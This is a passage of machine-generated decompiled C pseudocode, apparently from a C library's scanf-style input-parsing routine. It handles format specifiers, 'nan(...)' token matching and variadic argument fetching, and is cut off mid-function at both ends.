        uVar15 = 0x10;
        *(int *)local_6b0[5] = local_6d4;
        goto LAB_0042170c;
      }
      pbVar43 = *(undefined **)((long)*pauVar46 + 8);
      if (pbVar43 < *(byte **)pauVar46[1]) {
        *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
        uVar48 = (ulong)*pbVar43;
      }
      else {
        local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
        local_700 = pauVar53;
        uVar21 = FUN_0042e8ac(pauVar46);
        uVar48 = uVar21 & 0xffffffff;
        pauVar53 = local_700;
        uVar14 = (uint)local_6f0;
        if ((int)uVar21 == -1) {
          uVar15 = 0x10;
          local_6d4 = *(int *)local_6b0[5];
          uVar47 = 0xffffffff;
          goto LAB_0042170c;
        }
      }
      pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
      uVar15 = 0x10;
      goto LAB_00421624;
    }
    if (*(int *)(*(undefined **)pauVar53[7] + (uVar48 & 0xff) * 4) != 0x62) goto LAB_004215dc;
    if (uVar15 != 2) {
      if ((local_758 >> 2 & 1) == 0) goto LAB_004215dc;
      if (uVar15 != 0) goto LAB_0042221c;
    }
    if ((int)uVar14 < 1) {
      uVar14 = 0xffffffff;
    }
    else {
      uVar14 = uVar14 - 1;
      if (uVar14 == 0) goto switchD_0042044c_default;
    }
    if (uVar47 != 0xffffffff) {
      pbVar43 = *(undefined **)((long)*pauVar46 + 8);
      if (pbVar43 < *(byte **)pauVar46[1]) {
        *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
        uVar48 = (ulong)*pbVar43;
      }
      else {
        local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
        local_700 = pauVar53;
        uVar21 = FUN_0042e8ac(pauVar46);
        uVar48 = uVar21 & 0xffffffff;
        pauVar53 = local_700;
        uVar14 = (uint)local_6f0;
        if ((int)uVar21 == -1) {
          uVar15 = 2;
          local_6d4 = *(int *)local_6b0[5];
          uVar47 = 0xffffffff;
          goto LAB_0042170c;
        }
      }
      pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
      uVar15 = 2;
      goto LAB_00421624;
    }
    uVar15 = 2;
    *(int *)local_6b0[5] = local_6d4;
    goto LAB_0042170c;
  }
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar47);
  local_700 = pauVar53;
  uVar21 = FUN_0042e8ac(pauVar46);
  uVar48 = uVar21 & 0xffffffff;
  pauVar53 = local_700;
  uVar14 = (uint)local_6f0;
  if ((int)uVar21 != -1) goto LAB_004221bc;
  local_6d4 = *(int *)local_6b0[5];
  uVar47 = 0xffffffff;
  if (uVar15 != 0) {
    if ((uVar15 == 10) && (((uint)local_6c0 >> 10 & 1) != 0)) goto LAB_00422a64;
    goto LAB_0042170c;
  }
  if (((uint)local_6c0 >> 10 & 1) != 0) goto LAB_00422a64;
LAB_00422f88:
  uVar15 = 10;
LAB_0042170c:
  if (local_4a0 == (undefined1 (*) [16])0x0) goto LAB_004214ac;
LAB_00421710:
  if (local_490 == local_4a0) {
LAB_0042226c:
    if ((((uint)local_6c0 >> 0xc & 1) == 0) || (uVar47 != 0x28 || uVar14 < 5)) {
LAB_004226b0:
      pauVar58 = local_6a0;
      pauVar57 = local_698;
      if (uVar47 == 0xffffffff) goto switchD_0042044c_default;
LAB_004226d0:
      pauVar58 = local_6a0;
      local_698 = pauVar46;
      FUN_0042f3ec(pauVar46,uVar47 & 0xff);
      pauVar46 = local_698;
      goto switchD_0042044c_default;
    }
    pbVar43 = *(undefined **)((long)*pauVar46 + 8);
    puVar36 = *(undefined **)pauVar53[7];
    if (pbVar43 < *(byte **)pauVar46[1]) {
      *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
      uVar47 = (uint)*pbVar43;
      uVar14 = uVar47;
    }
    else {
      local_6f0 = pauVar53;
      uVar47 = FUN_0042e8ac(pauVar46);
      pauVar58 = local_6a0;
      pauVar57 = local_698;
      if (uVar47 == 0xffffffff) goto switchD_0042044c_default;
      uVar14 = uVar47 & 0xff;
      pauVar53 = local_6f0;
    }
    pauVar57 = local_698;
    if (*(int *)(puVar36 + (ulong)uVar14 * 4) != 0x6e) goto LAB_004226d0;
    pbVar43 = *(undefined **)((long)*pauVar46 + 8);
    puVar36 = *(undefined **)pauVar53[7];
    if (pbVar43 < *(byte **)pauVar46[1]) {
      *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
      uVar47 = (uint)*pbVar43;
      uVar14 = uVar47;
    }
    else {
      local_6f0 = pauVar53;
      uVar47 = FUN_0042e8ac(pauVar46);
      if (uVar47 == 0xffffffff) {
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (*(int *)(puVar36 + 0x3fc) != 0x69) goto switchD_0042044c_default;
        iVar16 = *(int *)(*(undefined **)local_6f0[7] + 0x3fc);
        goto joined_r0x00428dac;
      }
      uVar14 = uVar47 & 0xff;
      pauVar53 = local_6f0;
    }
    pauVar57 = local_698;
    if (*(int *)(puVar36 + (ulong)uVar14 * 4) != 0x69) goto LAB_004226d0;
    pbVar43 = *(undefined **)((long)*pauVar46 + 8);
    puVar36 = *(undefined **)pauVar53[7];
    if (pbVar43 < *(byte **)pauVar46[1]) {
      *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
      uVar47 = (uint)*pbVar43;
      uVar14 = uVar47;
    }
    else {
      local_6f0 = pauVar53;
      uVar47 = FUN_0042e8ac(pauVar46);
      if (uVar47 == 0xffffffff) {
        iVar16 = *(int *)(puVar36 + 0x3fc);
joined_r0x00428dac:
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (iVar16 == 0x6c) {
          *(undefined4 *)local_6b0[5] = *(undefined4 *)local_6b0[5];
        }
        goto switchD_0042044c_default;
      }
      uVar14 = uVar47 & 0xff;
      pauVar53 = local_6f0;
    }
    pauVar57 = local_698;
    if (*(int *)(puVar36 + (ulong)uVar14 * 4) != 0x6c) goto LAB_004226d0;
    pbVar43 = *(undefined **)((long)*pauVar46 + 8);
    if (pbVar43 < *(byte **)pauVar46[1]) {
      *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
      uVar47 = (uint)*pbVar43;
    }
    else {
      local_6f0 = pauVar53;
      uVar47 = FUN_0042e8ac(pauVar46);
      pauVar53 = local_6f0;
      pauVar58 = local_6a0;
      pauVar57 = local_698;
      if (uVar47 == 0xffffffff) goto switchD_0042044c_default;
    }
    pauVar23 = local_490;
    pauVar57 = local_698;
    if (uVar47 != 0x29) goto LAB_004226d0;
    if (local_4a0 != local_498) {
      (*local_4a0)[0] = 0x30;
      local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
LAB_00422368:
      pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 4);
      uVar18 = 0x29;
      goto LAB_00421774;
    }
    if (local_4a0 == (undefined1 (*) [16])0x0) goto LAB_00422368;
    local_700 = (undefined1 (*) [16])CONCAT44(local_700._4_4_,0x29);
    local_6f0 = local_4a0;
    local_720 = pauVar53;
    uVar21 = FUN_0043ba20();
    if ((uVar21 & 1) != 0) {
      pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 4);
      local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
      local_4a0 = (undefined1 (*) [16])((long)local_490 + ((long)local_6f0 - (long)pauVar23) + 1);
      *(byte *)((long)local_490 + ((long)local_6f0 - (long)pauVar23)) = 0x30;
      pauVar53 = local_720;
      uVar18 = (uint)local_700;
      goto LAB_00421774;
    }
LAB_004293b8:
    local_4a0 = (undefined1 (*) [16])0x0;
    local_498 = (undefined1 (*) [16])0x0;
    goto LAB_004214ac;
  }
  if ((long)local_4a0 - (long)local_490 == 1) {
LAB_0042269c:
    if (((*local_490)[0] - 0x2b & 0xfd) == 0) goto LAB_004226b0;
  }
  if (uVar47 == 0xffffffff) {
LAB_00422030:
    uVar18 = 0xffffffff;
    if (local_4a0 != local_498) goto LAB_0042177c;
LAB_00422044:
    pauVar27 = local_490;
    pauVar23 = local_498;
    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar18);
    local_700 = pauVar53;
    uVar21 = FUN_0043ba20(&local_490);
    if ((uVar21 & 1) == 0) goto LAB_004293b8;
    local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
    local_4a0 = (undefined1 (*) [16])((long)local_490 + ((long)pauVar23 - (long)pauVar27));
    *(byte *)((long)local_490 + ((long)pauVar23 - (long)pauVar27)) = 0;
    pauVar53 = local_700;
    uVar18 = (uint)local_6f0;
  }
  else {
    pauVar59 = (undefined1 (*) [16])((long)pauVar59[-1] + 0xf);
    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar47);
    local_700 = pauVar53;
    FUN_0042f3ec(pauVar46,uVar47 & 0xff);
    pauVar53 = local_700;
    uVar18 = (uint)local_6f0;
LAB_00421774:
    if (local_4a0 == local_498) {
      if (local_498 == (undefined1 (*) [16])0x0) goto LAB_004214ac;
      goto LAB_00422044;
    }
LAB_0042177c:
    (*local_4a0)[0] = 0;
  }
  local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
  if (local_4a0 == (undefined1 (*) [16])0x0) goto LAB_004214ac;
  uVar14 = (uint)local_6c0;
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar18);
  local_700 = pauVar53;
  if (((uint)local_6c0 >> 6 & 1) == 0) {
    uVar22 = FUN_0046d560(local_490,&local_688,uVar15,(uint)local_6c0 & 0x80);
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    if (local_490 == local_688) goto switchD_0042044c_default;
    uVar14 = (uint)local_6c0;
    uVar47 = (uint)local_6f0;
    if ((uVar14 >> 3 & 1) != 0) goto LAB_00421854;
    if (((ulong)local_6c0 & 1) == 0) {
      if ((uVar14 >> 2 & 1) != 0) {
        if ((uint)local_6f8 == 0) goto LAB_0042396c;
        uVar21 = *(ulong *)*local_710;
        local_640 = *local_710;
        local_630 = local_710[1];
        iVar16 = (uint)local_6f8 + -1;
        if (iVar16 != 0) {
          bVar13 = false;
          iVar19 = local_630._8_4_;
          do {
            if (-1 < iVar19) goto LAB_00427894;
            iVar19 = iVar19 + 8;
            if (0 < iVar19) {
              iVar16 = iVar16 + -1;
              uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
              bVar13 = true;
              goto joined_r0x00427890;
            }
            iVar16 = iVar16 + -1;
            bVar13 = true;
          } while (iVar16 != 0);
          goto LAB_004278f8;
        }
LAB_00428b6c:
        uVar39 = (undefined2)uVar22;
        uVar47 = (uint)local_6f0;
        iVar16 = local_630._8_4_;
LAB_00423a50:
        if ((iVar16 < 0) && (iVar16 + 7 < 0 != SCARRY4(iVar16,7))) {
          plVar24 = (long *)(local_640._8_8_ + (long)iVar16);
        }
        else {
          plVar24 = (long *)local_640._0_8_;
          local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
        }
        goto LAB_00423990;
      }
      if ((uVar14 >> 9 & 1) != 0) {
        if ((uint)local_6f8 == 0) goto LAB_00425e90;
        uVar21 = *(ulong *)*local_710;
        local_640 = *local_710;
        uVar8 = local_640._8_8_;
        local_630 = local_710[1];
        iVar16 = (uint)local_6f8 + -1;
        if (iVar16 != 0) {
          bVar13 = false;
          iVar19 = local_630._8_4_;
          do {
            if (-1 < iVar19) goto LAB_00429f38;
            iVar19 = iVar19 + 8;
            if (0 < iVar19) {
              iVar16 = iVar16 + -1;
              uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
              bVar13 = true;
              local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
              goto joined_r0x00429f34;
            }
            iVar16 = iVar16 + -1;
            bVar13 = true;
          } while (iVar16 != 0);
          goto LAB_00426060;
        }
LAB_00426014:
        uVar38 = (undefined1)uVar22;
        uVar47 = (uint)local_6f0;
        iVar16 = local_630._8_4_;
LAB_00425f68:
        if ((iVar16 < 0) && (iVar16 + 7 < 0 != SCARRY4(iVar16,7))) {
          plVar24 = (long *)(local_640._8_8_ + (long)iVar16);
        }
        else {
          plVar24 = (long *)local_640._0_8_;
          local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
        }
        goto LAB_00425eb4;
      }
      if ((uint)local_6f8 == 0) goto LAB_004259cc;
      uVar21 = *(ulong *)*local_710;
      local_640 = *local_710;
      local_630 = local_710[1];
      iVar16 = (uint)local_6f8 + -1;
      if (iVar16 != 0) {
        bVar13 = false;
        iVar19 = local_630._8_4_;
        do {
          if (-1 < iVar19) goto LAB_00425af4;
          iVar19 = iVar19 + 8;
          if (0 < iVar19) {
            iVar16 = iVar16 + -1;
            uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
            bVar13 = true;
            goto joined_r0x00425af0;
          }
          iVar16 = iVar16 + -1;
          bVar13 = true;
        } while (iVar16 != 0);
        goto LAB_00426048;
      }
LAB_00426338:
      uVar40 = (undefined4)uVar22;
      uVar47 = (uint)local_6f0;
      iVar16 = local_630._8_4_;
LAB_00425b28:
      if ((iVar16 < 0) && (iVar16 + 7 < 0 != SCARRY4(iVar16,7))) {
        plVar24 = (long *)(local_640._8_8_ + (long)iVar16);
      }
      else {
        plVar24 = (long *)local_640._0_8_;
        local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
      }
LAB_004259f0:
      *(undefined4 *)*plVar24 = uVar40;
      goto LAB_00421840;
    }
    if ((uint)local_6f8 == 0) goto LAB_00421814;
    local_640 = *local_710;
    uStack_6b8 = *(undefined8 *)(local_710[1] + 8);
    local_6c0 = *(undefined1 (**) [16])local_710[1];
    local_630 = local_710[1];
    plVar24 = local_640._0_8_;
    iVar16 = (uint)local_6f8 + -1;
    iVar19 = (int)uStack_6b8;
    if (iVar16 != 0) {
      bVar13 = false;
      iVar45 = (int)uStack_6b8;
      do {
        plVar30 = plVar24;
        if (-1 < iVar45) goto LAB_0042245c;
        iVar45 = iVar45 + 8;
        if (0 < iVar45) {
          iVar16 = iVar16 + -1;
          plVar30 = (long *)((long)plVar24 + 0xfU & 0xfffffffffffffff8);
          bVar13 = true;
          if (iVar16 == 0) goto LAB_004250b0;
          goto LAB_0042245c;
        }
        iVar16 = iVar16 + -1;
        bVar13 = true;
      } while (iVar16 != 0);
      goto LAB_00429404;
    }
    goto LAB_0042248c;
  }
  uVar22 = FUN_0041ef40();
  pauVar58 = local_6a0;
  pauVar57 = local_698;
  if (local_688 == local_490) goto switchD_0042044c_default;
  uVar47 = (uint)local_6f0;
  if ((uVar14 >> 3 & 1) == 0) {
    if (((ulong)local_6c0 & 1) != 0) {
      if ((uint)local_6f8 != 0) {
        local_640 = *local_710;
        uStack_6b8 = *(undefined8 *)(local_710[1] + 8);
        local_6c0 = *(undefined1 (**) [16])local_710[1];
        local_630 = local_710[1];
        plVar24 = local_640._0_8_;
        iVar16 = (uint)local_6f8 + -1;
        iVar19 = (int)uStack_6b8;
        if (iVar16 != 0) {
          bVar13 = false;
          iVar45 = (int)uStack_6b8;
          do {
            plVar30 = plVar24;
            if (-1 < iVar45) goto LAB_00425734;
            iVar45 = iVar45 + 8;
            if (0 < iVar45) {
              iVar16 = iVar16 + -1;
              plVar30 = (long *)((long)plVar24 + 0xfU & 0xfffffffffffffff8);
              bVar13 = true;
              if (iVar16 == 0) goto LAB_004250b0;
              goto LAB_00425734;
            }
            iVar16 = iVar16 + -1;
            bVar13 = true;
          } while (iVar16 != 0);
LAB_00429404:
          bVar13 = true;
          bVar34 = false;
          plVar24 = plVar30;
          uVar47 = (uint)local_6f0;
          iVar19 = (int)uStack_6b8;
          goto LAB_0042247c;
        }
        goto LAB_0042248c;
      }
LAB_00421814:
      uVar18 = local_670._8_4_;
      uVar47 = (uint)local_6f0;
      if ((int)local_670._8_4_ < 0) {
        iVar16 = local_670._8_4_ + 8;
        local_670._8_4_ = iVar16;
        if (0 < iVar16) goto LAB_00421828;
        plVar30 = (long *)(lStack_678 + (int)uVar18);
      }
      else {
LAB_00421828:
        plVar30 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
      }
      goto LAB_00421838;
    }
    if (((uint)local_6c0 >> 2 & 1) == 0) {
      if (((uint)local_6c0 >> 9 & 1) == 0) {
        if ((uint)local_6f8 != 0) {
          uVar21 = *(ulong *)*local_710;
          local_640 = *local_710;
          local_630 = local_710[1];
          iVar16 = (uint)local_6f8 + -1;
          if (iVar16 == 0) goto LAB_00426338;
          bVar13 = false;
          iVar19 = local_630._8_4_;
          do {
            if (-1 < iVar19) goto LAB_00425ff0;
            iVar19 = iVar19 + 8;
            if (0 < iVar19) {
              iVar16 = iVar16 + -1;
              uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
              bVar13 = true;
              goto joined_r0x00425fec;
            }
            iVar16 = iVar16 + -1;
            bVar13 = true;
          } while (iVar16 != 0);
LAB_00426048:
          uVar40 = (undefined4)uVar22;
          bVar13 = true;
          uVar47 = (uint)local_6f0;
          iVar16 = local_630._8_4_;
LAB_00425b18:
          if (bVar13) {
            local_630._8_4_ = iVar19;
            iVar16 = iVar19;
          }
          goto LAB_00425b28;
        }
LAB_004259cc:
        uVar40 = (undefined4)uVar22;
        uVar18 = local_670._8_4_;
        uVar47 = (uint)local_6f0;
        if ((int)local_670._8_4_ < 0) {
          iVar16 = local_670._8_4_ + 8;
          local_670._8_4_ = iVar16;
          if (iVar16 < 1) {
            plVar24 = (long *)(lStack_678 + (int)uVar18);
            goto LAB_004259f0;
          }
        }
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
        goto LAB_004259f0;
      }
      if ((uint)local_6f8 != 0) {
        uVar21 = *(ulong *)*local_710;
        local_640 = *local_710;
        local_630 = local_710[1];
        iVar16 = (uint)local_6f8 + -1;
        if (iVar16 == 0) goto LAB_00426014;
        bVar13 = false;
        iVar19 = local_630._8_4_;
        do {
          if (-1 < iVar19) goto LAB_00425f34;
          iVar19 = iVar19 + 8;
          if (0 < iVar19) {
            iVar16 = iVar16 + -1;
            uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
            bVar13 = true;
            goto joined_r0x00425f30;
          }
          iVar16 = iVar16 + -1;
          bVar13 = true;
        } while (iVar16 != 0);
LAB_00426060:
        uVar38 = (undefined1)uVar22;
        bVar13 = true;
        uVar47 = (uint)local_6f0;
        iVar16 = local_630._8_4_;
LAB_00425f58:
        if (bVar13) {
          local_630._8_4_ = iVar19;
          iVar16 = iVar19;
        }
        goto LAB_00425f68;
      }
LAB_00425e90:
      uVar38 = (undefined1)uVar22;
      uVar18 = local_670._8_4_;
      uVar47 = (uint)local_6f0;
      if ((int)local_670._8_4_ < 0) {
        iVar16 = local_670._8_4_ + 8;
        local_670._8_4_ = iVar16;
        if (iVar16 < 1) {
          plVar24 = (long *)(lStack_678 + (int)uVar18);
          goto LAB_00425eb4;
        }
      }
      plVar24 = local_680;
      local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
LAB_00425eb4:
      *(undefined1 *)*plVar24 = uVar38;
    }
    else {
      if ((uint)local_6f8 != 0) {
        uVar21 = *(ulong *)*local_710;
        local_640 = *local_710;
        local_630 = local_710[1];
        iVar16 = (uint)local_6f8 + -1;
        if (iVar16 == 0) goto LAB_00428b6c;
        bVar13 = false;
        iVar19 = local_630._8_4_;
        do {
          if (-1 < iVar19) goto LAB_00423a1c;
          iVar19 = iVar19 + 8;
          if (0 < iVar19) {
            iVar16 = iVar16 + -1;
            uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
            bVar13 = true;
            goto joined_r0x00423a18;
          }
          iVar16 = iVar16 + -1;
          bVar13 = true;
        } while (iVar16 != 0);
LAB_004278f8:
        uVar39 = (undefined2)uVar22;
        bVar13 = true;
        uVar47 = (uint)local_6f0;
        iVar16 = local_630._8_4_;
LAB_00423a40:
        if (bVar13) {
          local_630._8_4_ = iVar19;
          iVar16 = iVar19;
        }
        goto LAB_00423a50;
      }
LAB_0042396c:
      uVar39 = (undefined2)uVar22;
      uVar18 = local_670._8_4_;
      uVar47 = (uint)local_6f0;
      if ((int)local_670._8_4_ < 0) {
        iVar16 = local_670._8_4_ + 8;
        local_670._8_4_ = iVar16;
        if (iVar16 < 1) {
          plVar24 = (long *)(lStack_678 + (int)uVar18);
          goto LAB_00423990;
        }
      }
      plVar24 = local_680;
      local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
LAB_00423990:
      *(undefined2 *)*plVar24 = uVar39;
    }
    goto LAB_00421840;
  }
  goto LAB_00421854;
  while (pbVar20 = pbVar43 + 1, pbVar43 = pbVar43 + 2, *pbVar20 - 0x30 < 10) {
LAB_004211e4:
    if (9 < *pbVar43 - 0x30) break;
  }
LAB_004210c4:
  *(undefined4 *)local_6b0[5] = 0x16;
  goto switchD_0042044c_default;
LAB_004209c0:
  pauVar56 = (undefined1 (*) [16])0x50;
  if (iVar16 == 4) goto LAB_004209c8;
  if ((*(ushort *)(*(undefined **)((long)pauVar53[6] + 8) + -2) >> 0xd & 1) == 0) goto LAB_00420fe4;
LAB_004209b4:
  iVar16 = *(int *)local_6b0[5];
  goto LAB_004209c0;
LAB_00420fe4:
  *(undefined4 *)local_6b0[5] = uVar18;
  pauVar58 = local_6a0;
  pauVar57 = local_698;
  switch(uVar60) {
  case 0x25:
    *(int *)local_6b0[5] = local_6d4;
LAB_00420514:
joined_r0x0042051c:
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    if ((int)local_6a8 == 0) {
      local_6a8._4_4_ = (uint)((ulong)local_6a8 >> 0x20);
      local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,0xffffffff);
    }
    goto switchD_0042044c_default;
  case 0x26:
  case 0x27:
  case 0x28:
  case 0x29:
  case 0x2a:
  case 0x2b:
  case 0x2c:
  case 0x2d:
  case 0x2e:
  case 0x2f:
  case 0x30:
  case 0x31:
  case 0x32:
  case 0x33:
  case 0x34:
  case 0x35:
  case 0x36:
  case 0x37:
  case 0x38:
  case 0x39:
  case 0x3a:
  case 0x3b:
  case 0x3c:
  case 0x3d:
  case 0x3e:
  case 0x3f:
  case 0x40:
  case 0x42:
  case 0x44:
  case 0x48:
  case 0x49:
  case 0x4a:
  case 0x4b:
  case 0x4c:
  case 0x4d:
  case 0x4e:
  case 0x4f:
  case 0x50:
  case 0x51:
  case 0x52:
  case 0x54:
  case 0x55:
  case 0x56:
  case 0x57:
  case 0x59:
  case 0x5a:
  case 0x5c:
  case 0x5d:
  case 0x5e:
  case 0x5f:
  case 0x60:
  case 0x68:
  case 0x6a:
  case 0x6b:
  case 0x6c:
  case 0x6d:
  case 0x71:
  case 0x72:
  case 0x74:
  case 0x76:
  case 0x77:
    goto switchD_0042044c_default;
  case 0x41:
  case 0x45:
  case 0x46:
  case 0x47:
  case 0x58:
  case 0x61:
  case 0x62:
  case 100:
  case 0x65:
  case 0x66:
  case 0x67:
  case 0x69:
  case 0x6f:
  case 0x70:
  case 0x75:
  case 0x78:
LAB_0042152c:
    *(int *)local_6b0[5] = local_6d4;
    break;
  case 0x43:
    if (uVar14 == 0xffffffff) {
      if (((uint)local_6c0 >> 3 & 1) != 0) goto LAB_00429e28;
      uVar47 = 0xffffffff;
      uVar14 = 1;
    }
    else {
      if (((uint)local_6c0 >> 3 & 1) != 0) {
LAB_00429e28:
        *(int *)local_6b0[5] = local_6d4;
        goto LAB_00425254;
      }
      uVar47 = 0xffffffff;
    }
    goto LAB_00420bfc;
  case 0x53:
code_r0x00426cb0:
    if (((uint)local_6c0 >> 3 & 1) != 0) {
      *(int *)local_6b0[5] = local_6d4;
      goto LAB_00424bd4;
    }
    uVar47 = 0xffffffff;
LAB_00420a08:
    uVar21 = (ulong)((uint)local_6c0 & 0x2100);
    uVar18 = local_670._8_4_;
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    if (((ulong)local_6c0 & 0x2100) == 0) {
      if ((uint)local_6f8 != 0) {
        local_640 = *local_710;
        uStack_6e8 = *(ulong *)(local_710[1] + 8);
        local_6f0 = *(undefined1 (**) [16])local_710[1];
        local_630 = local_710[1];
        plVar24 = local_640._0_8_;
        uVar48 = uStack_6e8 & 0xffffffff;
        iVar16 = (uint)local_6f8 + -1;
        uVar15 = (uint)uStack_6e8;
        if (iVar16 == 0) goto LAB_00425ca4;
        bVar13 = false;
        do {
          plVar30 = plVar24;
          if (-1 < (int)uVar48) goto LAB_00425c74;
          uVar17 = (int)uVar48 + 8;
          uVar48 = (ulong)uVar17;
          if (0 < (int)uVar17) {
            iVar16 = iVar16 + -1;
            plVar30 = (long *)((long)plVar24 + 0xfU & 0xfffffffffffffff8);
            bVar13 = true;
            if (iVar16 == 0) goto LAB_0042910c;
            goto LAB_00425c74;
          }
          iVar16 = iVar16 + -1;
          bVar13 = true;
        } while (iVar16 != 0);
        bVar34 = false;
        goto LAB_00425c94;
      }
      if ((int)local_670._8_4_ < 0) {
        local_670._8_4_ = local_670._8_4_ + 8;
        if (0 < (int)local_670._8_4_) goto LAB_00423b00;
        plVar24 = (long *)(lStack_678 + (int)uVar18);
      }
      else {
LAB_00423b00:
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
      }
      goto LAB_00423b10;
    }
    if ((uint)local_6f8 != 0) {
      local_640 = *local_710;
      uStack_6c8 = *(ulong *)(local_710[1] + 8);
      local_630 = local_710[1];
      plVar24 = local_640._0_8_;
      uVar21 = uStack_6c8 & 0xffffffff;
      iVar16 = (uint)local_6f8 + -1;
      uVar15 = (uint)uStack_6c8;
      if (iVar16 == 0) goto LAB_00424758;
      bVar13 = false;
      do {
        plVar30 = plVar24;
        if (-1 < (int)uVar21) goto LAB_00424728;
        uVar17 = (int)uVar21 + 8;
        uVar21 = (ulong)uVar17;
        if (0 < (int)uVar17) {
          iVar16 = iVar16 + -1;
          plVar30 = (long *)((long)plVar24 + 0xfU & 0xfffffffffffffff8);
          bVar13 = true;
          if (iVar16 == 0) goto LAB_00424778;
          goto LAB_00424728;
        }
        iVar16 = iVar16 + -1;
        bVar13 = true;
      } while (iVar16 != 0);
      bVar34 = false;
      goto LAB_00424748;
    }
    if ((int)local_670._8_4_ < 0) {
      local_670._8_4_ = local_670._8_4_ + 8;
      if (0 < (int)local_670._8_4_) goto LAB_00420a3c;
      plVar24 = (long *)(lStack_678 + (int)uVar18);
    }
    else {
LAB_00420a3c:
      plVar24 = local_680;
      local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
    }
    goto LAB_00420a4c;
  case 0x5b:
    uVar47 = 0xffffffff;
LAB_00421b44:
    uVar18 = (uint)local_6c0;
    uVar48 = (ulong)local_6c0 & 8;
    uVar54 = (ulong)local_6c0 & 8;
    uVar29 = (ulong)local_6c0 & 8;
    uVar3 = (ulong)local_6c0 & 8;
    uVar4 = (ulong)local_6c0 & 8;
    uVar21 = (ulong)local_6c0 & 1;
    uVar40 = local_670._8_4_;
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    if (((ulong)local_6c0 & 1) == 0) {
      if (((ulong)local_6c0 & 8) != 0) goto LAB_00421c4c;
      if (((ulong)local_6c0 & 0x2100) == 0) {
        if ((uint)local_6f8 != 0) {
          uVar26 = *(ulong *)*local_710;
          local_640 = *local_710;
          local_630 = local_710[1];
          iVar16 = (uint)local_6f8 + -1;
          iVar19 = local_630._8_4_;
          if (iVar16 != 0) {
            bVar13 = false;
            iVar45 = local_630._8_4_;
            do {
              if (-1 < iVar45) goto LAB_00428c1c;
              iVar45 = iVar45 + 8;
              if (0 < iVar45) {
                iVar16 = iVar16 + -1;
                uVar26 = uVar26 + 0xf & 0xfffffffffffffff8;
                bVar13 = true;
                goto joined_r0x00428c18;
              }
              iVar16 = iVar16 + -1;
              bVar13 = true;
            } while (iVar16 != 0);
            goto LAB_00428c40;
          }
          goto LAB_00428c50;
        }
        if ((int)local_670._8_4_ < 0) {
          local_670._8_4_ = local_670._8_4_ + 8;
          if ((int)local_670._8_4_ < 1) {
            plVar24 = (long *)(lStack_678 + (int)uVar40);
            goto LAB_00425698;
          }
        }
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
        goto LAB_00425698;
      }
      if ((uint)local_6f8 != 0) {
        plVar24 = *(long **)*local_710;
        local_640 = *local_710;
        uStack_6c8 = *(ulong *)(local_710[1] + 8);
        local_630 = local_710[1];
        iVar16 = (uint)local_6f8 + -1;
        iVar19 = (uint)uStack_6c8;
        if (iVar16 == 0) goto LAB_00425654;
        bVar13 = false;
        iVar45 = (uint)uStack_6c8;
        do {
          plVar30 = plVar24;
          if (-1 < iVar45) goto LAB_00425624;
          iVar45 = iVar45 + 8;
          if (0 < iVar45) {
            iVar16 = iVar16 + -1;
            plVar30 = (long *)((long)plVar24 + 0xfU & 0xfffffffffffffff8);
            bVar13 = true;
            if (iVar16 == 0) goto LAB_0042936c;
            goto LAB_00425624;
          }
          iVar16 = iVar16 + -1;
          bVar13 = true;
        } while (iVar16 != 0);
        bVar34 = false;
        goto LAB_00425644;
      }
      if ((int)local_670._8_4_ < 0) {
        local_670._8_4_ = local_670._8_4_ + 8;
        if (0 < (int)local_670._8_4_) goto LAB_0042296c;
        plVar24 = (long *)(lStack_678 + (int)uVar40);
      }
      else {
LAB_0042296c:
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
      }
      goto LAB_0042297c;
    }
    if (((ulong)local_6c0 & 8) == 0) {
      if (((ulong)local_6c0 & 0x2100) == 0) {
        if ((uint)local_6f8 != 0) {
          uVar26 = *(ulong *)*local_710;
          local_640 = *local_710;
